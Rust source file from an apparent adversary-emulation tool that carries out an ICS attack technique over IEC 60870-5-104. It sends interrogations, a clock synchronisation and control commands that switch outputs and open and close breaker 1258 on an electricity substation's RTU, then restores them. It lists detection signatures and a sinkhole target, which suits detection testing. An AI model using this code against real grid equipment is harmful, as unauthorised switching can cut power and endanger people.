// SPDX-FileCopyrightText: GoCortexIO
// SPDX-License-Identifier: AGPL-3.0-or-later

//! The techniques that speak IEC 60870-5-104: T1692.001-IEC104, the
//! protocol's own commands.  Each is a `Flow` (flow.rs) over the frames and
//! the session of iec104.rs.

use super::flow::{over_the_guard, run_flow, Flow, Line, Run};
use super::iec104::{clock, interrogation, points, Iec104, CON, DOUBLE, EVERY_STATION, SELECT, SINGLE, STARTDT, TERM, TESTFR};
use super::wire::{cleanup, Kind, Spec};
use crate::config::TechniqueConfig;
use crate::safety::ics_target::{IcsService, Leg, StateChange};
use crate::techniques::{AttackTechnique, CleanupFuture, ExecuteFuture, Matrix, Technique};
use async_trait::async_trait;
use std::time::Duration;

/// Between two commands, as a control room's software leaves it (and
/// ot_lab.py).
const BETWEEN: Duration = Duration::from_millis(250);

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Iec104Op {
    /// T1692.001-IEC104.
    Control,
}

/// The technique's services and connections.
pub const fn legs(op: Iec104Op) -> &'static [Leg] {
    match op {
        Iec104Op::Control => &[Leg { service: IcsService::Iec104, connections: 3 }],
    }
}

pub struct Iec104Flow {
    pub op: Iec104Op,
}

fn spec_of(op: Iec104Op) -> Spec {
    match op {
        Iec104Op::Control => Spec {
            id: "T1692.001-IEC104",
            name: "Unauthorized Message: Command Message (IEC 104)",
            category: "impair_process_control",
            legs: legs(op),
            matrix: Matrix::Ics,
            description: "Commands an electricity substation's remote terminal unit as a control room does, with \
                          IEC 60870-5-104's own messages: a test frame and an interrogation of every station; the \
                          clock set; then, after an interrogation of station 1, output 10 switched on and off with \
                          select and execute, output 34 on and off with direct single commands, and breaker 1258 \
                          opened and closed with direct double commands. Three connections. Everything switched is \
                          put back, and a last interrogation checks it.",
            detection: "IEC 104 control commands (types 45 and 46), a clock synchronisation (type 103) or an \
                        interrogation of the broadcast address (65535) from a host that is not the control centre; \
                        a new IEC 104 client on TCP 2404. The sinkhole answers as an RTU on \
                        sinkhole.signalbench.sigre.xyz:2404."
                .to_string(),
            log: "/tmp/signalbench_t1692_001_iec104.log",
            plan: "send TESTFR, STARTDT and an interrogation of station 65535; on a second connection STARTDT and a \
                   clock synchronisation; on a third STARTDT, an interrogation of station 1, output 10 on and off \
                   (select, execute), output 34 on and off (single commands), breaker 1258 off and on (double \
                   commands) and the interrogation again"
                .to_string(),
            polling: None,
            saves: None,
        },
    }
}

#[async_trait]
impl AttackTechnique for Iec104Flow {
    fn info(&self) -> Technique {
        spec_of(self.op).info()
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(run_flow(self, config, dry_run, over_the_guard))
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(cleanup(artifacts))
    }
}

#[async_trait]
impl Flow for Iec104Flow {
    fn spec(&self) -> Spec {
        spec_of(self.op)
    }

    async fn exchange<L: Line>(&self, run: &Run<'_, L>) {
        match self.op {
            Iec104Op::Control => {
                run.part(IcsService::Iec104, "every station", every_station(run)).await;
                run.part(IcsService::Iec104, "clock", set_clock(run)).await;
                run.part(IcsService::Iec104, "commands", commands(run)).await;
            }
        }
    }
}

/// What a scanner sends (Nmap's iec-identify): TESTFR, STARTDT and an
/// interrogation of the broadcast address.
async fn every_station<L: Line>(run: &Run<'_, L>) -> Result<String, String> {
    let mut call = run.dial(IcsService::Iec104).await?;
    let mut iec = Iec104::on(&mut call);
    iec.control(TESTFR).await?;
    iec.control(STARTDT).await?;
    let what = "C_IC_NA_1 interrogation of station 65535 (all)";
    let mut answers = iec.ask(Kind::Read, what, &interrogation(EVERY_STATION), TERM).await?;
    answers.extend(iec.rest().await);
    call.end().await;
    let mut stations: Vec<String> = answers.iter().map(|a| u16::from_le_bytes([a[4], a[5]]).to_string()).collect();
    stations.dedup();
    Ok(format!(
        "TESTFR and STARTDT confirmed, {} messages from stations {} for the interrogation of station 65535",
        answers.len(),
        stations.join(", ")
    ))
}

/// A clock synchronisation as a connection's first message.
async fn set_clock<L: Line>(run: &Run<'_, L>) -> Result<String, String> {
    let mut call = run.dial(IcsService::Iec104).await?;
    let mut iec = Iec104::on(&mut call);
    iec.control(STARTDT).await?;
    let now = run.now();
    let what = "C_CS_NA_1 clock synchronisation of station 1";
    iec.ask(Kind::Change(StateChange::Clock), what, &clock(1, now), CON).await?;
    call.end().await;
    Ok(format!("station 1's set to {}", now.format("%Y-%m-%d %H:%M:%S%.3f")))
}

/// An output or a breaker, and how it is switched: `away`, then `back` to
/// what it was.
struct Switch {
    kind: u8,
    ioa: u32,
    /// Select before execute.
    select: bool,
    away: u8,
    back: u8,
}

/// Each way the protocol has: a single command with select and execute, a
/// direct one, a direct double command (1 is off, 2 on).
const SWITCHES: [Switch; 3] = [
    Switch { kind: SINGLE, ioa: 10, select: true, away: 1, back: 0 },
    Switch { kind: SINGLE, ioa: 34, select: false, away: 1, back: 0 },
    Switch { kind: DOUBLE, ioa: 1258, select: false, away: 1, back: 2 },
];

/// Station 1's `SWITCHES` switched and put back; no STOPDT: the connection's
/// close ends it, as a control room's does.
async fn commands<L: Line>(run: &Run<'_, L>) -> Result<String, String> {
    let mut call = run.dial(IcsService::Iec104).await?;
    let mut iec = Iec104::on(&mut call);
    iec.control(STARTDT).await?;
    let ask = interrogation(1);
    let before = points(&iec.ask(Kind::Read, "C_IC_NA_1 interrogation of station 1", &ask, TERM).await?);
    for s in &SWITCHES {
        let mut executed = false;
        let away = order(run, &mut iec, s, s.away, &mut executed).await;
        if executed {
            // Whatever came of it: one whose answer was lost may have been
            // carried out.
            let back = run.put_back(order(run, &mut iec, s, s.back, &mut false)).await;
            if back.is_err() {
                run.left(format!("station 1 output {}", s.ioa));
            }
            away.and(back)?;
        } else {
            away?;
        }
    }
    run.pause(BETWEEN).await;
    let after = points(&iec.ask(Kind::Read, "C_IC_NA_1 interrogation of station 1", &ask, TERM).await?);
    call.end().await;
    let moved: Vec<String> = before.iter().filter(|p| !after.contains(p)).map(|(ioa, _)| ioa.to_string()).collect();
    if !moved.is_empty() {
        run.left(format!("station 1 output {}", moved.join(", ")));
    }
    Ok(format!(
        "station 1's {} points read; output 10 on and off (select, execute), output 34 on and off (single commands), \
         breaker 1258 opened and closed (double commands), each confirmed{}",
        before.len(),
        if moved.is_empty() { "; every point as before" } else { "" }
    ))
}

/// `s` ordered to `value`; `executed` once the execute goes out.
async fn order<L: Line>(
    run: &Run<'_, L>,
    iec: &mut Iec104<'_, '_, L::Conn>,
    s: &Switch,
    value: u8,
    executed: &mut bool,
) -> Result<(), String> {
    if s.select {
        run.pause(BETWEEN).await;
        iec.command(s.kind, 1, s.ioa, SELECT | value).await?;
    }
    run.pause(BETWEEN).await;
    run.goes_on()?;
    *executed = true;
    iec.command(s.kind, 1, s.ioa, value).await
}
